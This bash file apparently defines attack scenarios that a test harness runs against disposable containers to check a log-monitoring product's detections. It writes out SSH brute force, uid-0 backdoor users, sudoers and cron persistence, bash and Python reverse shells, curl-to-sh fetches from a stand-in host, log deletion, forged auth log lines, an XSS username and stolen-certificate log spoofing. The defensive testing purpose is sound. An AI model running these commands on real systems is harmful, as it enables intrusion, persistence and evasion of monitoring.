# shellcheck shell=bash
# Attack implementations for run.sh. Each scn_<ID> runs against disposable containers:
#   T  primary target container, TIP its address   (T2/TIP2, T3/TIP3 for extra servers)
#   A  this scenario's attacker container, AIP its address
# Targets are throwaway containers enrolled into a throwaway tenant. Nothing here
# touches a real server, and no response action is ever approved or executed.

SSH_OPTS=(-q -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o ConnectTimeout=10 -o LogLevel=ERROR)
SINK=http://203.0.113.10   # TEST-NET-3, never routable: downloads fail, the command line is what matters

pw() { echo "Pw-$1-1"; }
on() { $DOCKER exec -i "$1" bash -c "$2"; }

# sshp ATTACKER IP USER [CMD] [PASSWORD]: password login, then CMD on the target
sshp() {
  local a=$1 ip=$2 u=$3 cmd=${4:-true} p=${5:-$(pw "$3")}
  $DOCKER exec -i "$a" sshpass -p "$p" ssh "${SSH_OPTS[@]}" -o PreferredAuthentications=password \
    -o PubkeyAuthentication=no -o NumberOfPasswordPrompts=1 -l "$u" "$ip" "$cmd"
}
# sshk ATTACKER IP USER KEY [CMD]: key login with /root/KEY on the attacker
sshk() {
  local a=$1 ip=$2 u=$3 key=$4 cmd=${5:-true}
  $DOCKER exec -i "$a" ssh "${SSH_OPTS[@]}" -i "/root/$key" -o IdentitiesOnly=yes \
    -o PreferredAuthentications=publickey -l "$u" "$ip" "$cmd"
}
# ssudo ATTACKER IP USER CMD: password login, then sudo CMD with the user's password on stdin
ssudo() { sshp "$1" "$2" "$3" "echo $(pw "$3") | sudo -S -p '' $4"; }
# brute ATTACKER IP USER N: N failed password logins, one per connection, 5 at a time.
# USER may contain %d, replaced by the attempt number (enumeration).
brute() {
  $DOCKER exec -i "$1" bash -c '
    ip=$1 u=$2 n=$3
    for i in $(seq "$n"); do
      user=${u//%d/$i}
      sshpass -p "wrong-$i" ssh -q -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
        -o ConnectTimeout=10 -o PreferredAuthentications=password -o PubkeyAuthentication=no \
        -o NumberOfPasswordPrompts=1 -l "$user" "$ip" true 2>/dev/null &
      (( i % 5 == 0 )) && wait
    done
    wait; true' _ "$2" "$3" "$4"
}
# extra_attacker NAME NETWORK IP: another attacker box (distributed attacks, other networks)
extra_attacker() {
  $DOCKER rm -f "$1" >/dev/null 2>&1 || true
  $DOCKER run -d --name "$1" --label asim=1 --network "$2" --ip "$3" asim-attacker >/dev/null
  EXTRA+=("$1")
}
ext_ip() { $DOCKER inspect -f "{{(index .NetworkSettings.Networks \"$EXT_NET\").IPAddress}}" "$1"; }
flood() { on "$1" "su bob -c 'for i in \$(seq $2); do echo \"app noise line \$i\"; done | logger -t app-noise'"; }

# --- initial access ------------------------------------------------------------------
scn_A01() { brute "$A" "$TIP" alice 25; }
scn_A02() { for u in alice bob carol dave erin frank gina; do brute "$A" "$TIP" "$u" 3; done; }
scn_A03() { brute "$A" "$TIP" 'nouser%d' 25; }
scn_A04() { brute "$A" "$TIP" alice 8; sshp "$A" "$TIP" alice id; }
scn_A05() { sshp "$A" "$TIP" root id; }
scn_A06() { sshp "$A" "$TIP" www-data id; }
scn_A07() { on "$T" 'usermod -L carol'; sleep 2; sshk "$A" "$TIP" carol k1 id; }
scn_A08() {
  for _ in 1 2 3; do sshp "$A" "$TIP" alice true; sleep 1; done
  sleep 35   # the history must be stored before the new login is judged
  $DOCKER network connect "$EXT_NET" "$T"
  extra_attacker "$A-x" "$EXT_NET" "$EXT_PREFIX.$((10 + N))"
  sshp "$A-x" "$(ext_ip "$T")" alice id
}
scn_A09() { for _ in 1 2 3; do sshk "$A" "$TIP" alice k1; sleep 1; done; sleep 35; sshk "$A" "$TIP" alice k2 id; }
scn_A10() { brute "$A" "$TIP" alice 15; }
scn_A11() {
  local k
  for k in 1 2 3 4 5; do extra_attacker "$A-d$k" "$NET" "$DIST_PREFIX.$((200 + k))"; done
  for k in 1 2 3 4 5; do brute "$A-d$k" "$TIP" alice 5 & done; wait
}
scn_A12() { local ip; for ip in "$TIP" "$TIP2" "$TIP3"; do brute "$A" "$ip" alice 1; brute "$A" "$ip" bob 1; brute "$A" "$ip" carol 1; done; }
scn_A13() { brute "$A" "$TIP" 'x from 198.51.100.7 port 22 ssh2' 22; }

# --- persistence and privilege escalation ------------------------------------------------
scn_P01() { ssudo "$A" "$TIP" alice 'useradd -m -s /bin/bash sysupdate'; }
scn_P02() { ssudo "$A" "$TIP" alice 'useradd -o -u 0 -g 0 -M -s /bin/bash toor'; }
scn_P03() { ssudo "$A" "$TIP" alice 'usermod -o -u 0 erin'; }
scn_P04() { ssudo "$A" "$TIP" alice 'usermod -aG sudo bob'; }
scn_P05() { ssudo "$A" "$TIP" alice 'gpasswd -a bob sudo'; }
scn_P06() { ssudo "$A" "$TIP" alice "bash -c 'echo \"bob ALL=(ALL) NOPASSWD:ALL\" > /etc/sudoers.d/90-bob'"; }
scn_P07() { ssudo "$A" "$TIP" alice "bash -c 'echo svc:x:0:0::/root:/bin/bash >> /etc/passwd'"; }
scn_P08() { sshp "$A" "$TIP" alice "echo '*/5 * * * * /home/alice/.cache/upd' | crontab -"; }
scn_P09() { ssudo "$A" "$TIP" alice "bash -c 'cp /bin/true /tmp/.u && printf \"* * * * * root /tmp/.u\\n\" > /etc/cron.d/0update'"; }
scn_P10() {
  ssudo "$A" "$TIP" alice "bash -c 'printf \"[Service]\\nExecStart=/bin/sleep infinity\\n[Install]\\nWantedBy=multi-user.target\\n\" > /etc/systemd/system/sysupd.service && systemctl daemon-reload && systemctl enable --now sysupd'"
}
scn_P11() { sshp "$A" "$TIP" bob "mkdir -p ~/.ssh && echo '$($DOCKER exec "$A" cat /root/k2.pub)' >> ~/.ssh/authorized_keys"; }
scn_P12() { sshp "$A" "$TIP" alice "echo $(pw alice) | sudo -S -p '' bash"; }
scn_P13() { sshp "$A" "$TIP" alice "echo $(pw alice) | sudo -S -p '' su -"; }
scn_P14() { ssudo "$A" "$TIP" bob id || true; }
scn_P15() { sshp "$A" "$TIP" alice "printf 'a\nb\nc\n' | sudo -S -p '' id" || true; }
scn_P16() { local _; for _ in 1 2 3; do sshp "$A" "$TIP" bob "printf 'wrong\n' | script -qec 'su alice -c true' /dev/null" || true; sleep 3; done; }
scn_P17() { ssudo "$A" "$TIP" alice "bash -c 'cp /bin/bash /var/tmp/.sh && chmod 4755 /var/tmp/.sh'"; sshp "$A" "$TIP" bob '/var/tmp/.sh -p -c id'; }
scn_P18() { ssudo "$A" "$TIP" dave 'cat /etc/shadow' || true; }

# --- execution --------------------------------------------------------------------------
scn_E01() { ssudo "$A" "$TIP" alice "bash -c 'curl -fsS --max-time 3 $SINK/x.sh | sh'" || true; }
scn_E02() { ssudo "$A" "$TIP" alice "bash -c 'bash -i >& /dev/tcp/$AIP/4444 0>&1'" || true; }
scn_E03() { sshp "$A" "$TIP" alice "echo '* * * * * curl -fsS --max-time 3 $SINK/m.sh | sh' | crontab -"; }
scn_E04() { sshp "$A" "$TIP" alice 'cp /bin/true /dev/shm/kworkerd && chmod +x /dev/shm/kworkerd'; ssudo "$A" "$TIP" alice /dev/shm/kworkerd || true; }
scn_E05() { ssudo "$A" "$TIP" alice "bash -c 'echo aWQK | base64 -d | bash'"; }
scn_E06() { sshp "$A" "$TIP" alice "curl -fsS --max-time 3 $SINK/x.sh | sh" || true; }
scn_E07() {
  ssudo "$A" "$TIP" alice "python3 -c 'import socket,os;s=socket.socket();s.connect((\"$AIP\",4444));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.system(\"/bin/sh\")'" || true
}
scn_E08() { ssudo "$A" "$TIP" alice "bash -c 'c=cur; \${c}l -fsS --max-time 3 $SINK/x | s\"\"h'" || true; }
scn_E09() { $DOCKER exec -u www-data "$T" bash -c "curl -fsS --max-time 3 $SINK/x.sh | sh" || true; }

# --- defense evasion --------------------------------------------------------------------
scn_D01() { ssudo "$A" "$TIP" alice 'systemctl stop rsyslog'; }
scn_D02() { ssudo "$A" "$TIP" alice "bash -c 'kill -STOP \$(pidof rsyslogd)'"; }
scn_D03() { ssudo "$A" "$TIP" alice 'truncate -s 0 /var/log/auth.log'; }
scn_D04() { ssudo "$A" "$TIP" alice 'rm -f /root/.bash_history'; }
scn_D05() { ssudo "$A" "$TIP" alice 'journalctl --vacuum-time=1s'; }
scn_D06() { on "$T" ': > /var/log/auth.log'; }
quiet_auth() {   # drop auth/authpriv before Bastion's forwarding rule, then restart rsyslog
  printf '%s\n' 'if $syslogfacility-text == ["auth", "authpriv"] then stop' | sshp "$A" "$TIP" alice 'cat > /tmp/q.conf'
  ssudo "$A" "$TIP" alice 'cp /tmp/q.conf /etc/rsyslog.d/00-quiet.conf'
  ssudo "$A" "$TIP" alice 'systemctl restart rsyslog'
  sleep 5
}
beats() {   # run the heartbeat now, as its timer would every 5 minutes (seq = epoch second)
  local n
  for n in $(seq "${1:-2}"); do on "$T" "systemctl start bastion-heartbeat.service"; sleep 2; done
}
scn_D07() { beats 1; quiet_auth; brute "$A" "$TIP" alice 25; beats 2; }
scn_D08() { ssudo "$A" "$TIP" alice 'apt-get purge -y -q rsyslog' >/dev/null; }
scn_D09() { ssudo "$A" "$TIP" alice 'apt-get install -y -q nmap' >/dev/null; }
scn_D10() { ssudo "$A" "$TIP" alice 'apt-get purge -y -q ufw' >/dev/null; }
scn_D11() { flood "$T" 20000 & brute "$A" "$TIP" alice 25; wait; }
scn_D12() { ssudo "$A" "$TIP" alice "bash -c 'kill -9 \$(pidof rsyslogd)'"; }

# --- log integrity -----------------------------------------------------------------------
scn_L01() {
  sshp "$A" "$TIP" bob "for i in \$(seq 25); do logger -p auth.info -t 'sshd[999]' 'Failed password for root from 203.0.113.66 port 4242 ssh2'; done"
}
scn_L02() {
  sshp "$A" "$TIP" bob "for i in \$(seq 6); do logger -p auth.info -t 'sshd[998]' 'Failed password for alice from 192.0.2.50 port 5000 ssh2'; done; logger -p auth.info -t 'sshd[998]' 'Accepted password for alice from 192.0.2.50 port 5000 ssh2'"
}
scn_L05() {
  # The ssh client rejects metacharacters in a command-line user (CVE-2023-51385 fix),
  # not in a config file, which is what a hostile client would use anyway.
  $DOCKER exec -i "$A" bash -c '
    printf "Host t\n  HostName %s\n  User \033[31mred\033[0m<script>alert(1)</script>\n" "$1" > /root/l05.cfg
    for i in $(seq 22); do
      sshpass -p "wrong-$i" ssh -F /root/l05.cfg -q -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null \
        -o PreferredAuthentications=password -o PubkeyAuthentication=no -o NumberOfPasswordPrompts=1 t true 2>/dev/null
    done; true' _ "$TIP"
}
scn_X01() {
  # Root on server 1 copies its client certificate and sends lines that claim to be server 2.
  local d=/root/stolen other=${T2#asim-}
  $DOCKER exec "$A" mkdir -p "$d"
  for f in client.pem client.key ca.pem; do $DOCKER exec "$T" cat "/etc/bastion/$f" | $DOCKER exec -i "$A" sh -c "cat > $d/$f"; done
  $DOCKER exec -i "$A" bash -c '
    d=$1 other=$2 rcv=$3
    for i in $(seq 25); do
      msg="<38>1 $(date -u +%Y-%m-%dT%H:%M:%S.000000+00:00) $other sshd 4242 - - Failed password for root from 203.0.113.77 port 4$i ssh2"
      printf "%d %s" "${#msg}" "$msg"
    done | openssl s_client -quiet -connect "$rcv:6514" -servername "$rcv" \
      -cert "$d/client.pem" -key "$d/client.key" -CAfile "$d/ca.pem" 2>/dev/null; true' _ "$d" "$other" "$RECEIVER_NAME"
}

# --- chains -------------------------------------------------------------------------------
scn_K1() {
  brute "$A" "$TIP" alice 22
  sshp "$A" "$TIP" alice id
  sshp "$A" "$TIP" alice "echo $(pw alice) | sudo -S -p '' bash"
  ssudo "$A" "$TIP" alice 'useradd -o -u 0 -g 0 -M -s /bin/bash toor'
  sshp "$A" "$TIP" alice "echo '@reboot /home/alice/.u' | crontab -"
  ssudo "$A" "$TIP" alice 'systemctl stop rsyslog'
}
scn_K2() {
  local ip
  for ip in "$TIP" "$TIP2" "$TIP3"; do for u in alice bob carol; do brute "$A" "$ip" "$u" 3; done; done
  sshp "$A" "$TIP" alice id
  # lateral movement: from server 1, with alice's password, to server 2
  sshp "$A" "$TIP" alice "sshpass -p $(pw alice) ssh -q -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o PubkeyAuthentication=no alice@$TIP2 \"echo $(pw alice) | sudo -S -p '' apt-get install -y -q nmap >/dev/null\""
}
scn_K3() {
  local EXT_NET=asim-ext1 EXT_PREFIX=172.30.78   # a network alice has never used in this tenant
  for _ in 1 2 3; do sshp "$A" "$TIP" alice true; sleep 1; done
  sleep 35
  $DOCKER network connect "$EXT_NET" "$T"
  extra_attacker "$A-x" "$EXT_NET" "$EXT_PREFIX.$((10 + N))"
  local xip; xip=$(ext_ip "$T")
  sshp "$A-x" "$xip" alice "echo '* * * * * curl -fsS --max-time 3 $SINK/xmrig.sh | sh' | crontab -"
  sshp "$A-x" "$xip" alice 'cp /bin/true /dev/shm/.xmrig'
  ssudo "$A-x" "$xip" alice /dev/shm/.xmrig || true
  ssudo "$A-x" "$xip" alice 'rm -f /root/.bash_history'
}
scn_K4() { quiet_auth; ssudo "$A" "$TIP" alice 'useradd -o -u 0 -g 0 -M -s /bin/bash toor'; ssudo "$A" "$TIP" alice 'usermod -aG sudo bob'; beats 2; }
scn_K5() {
  local k
  flood "$T" 20000 &
  for k in 1 2 3 4 5; do extra_attacker "$A-d$k" "$NET" "$DIST_PREFIX.$((220 + k))"; done
  for k in 1 2 3 4 5; do brute "$A-d$k" "$TIP" alice 5 & done; wait
  sshp "$A-d5" "$TIP" alice id
}
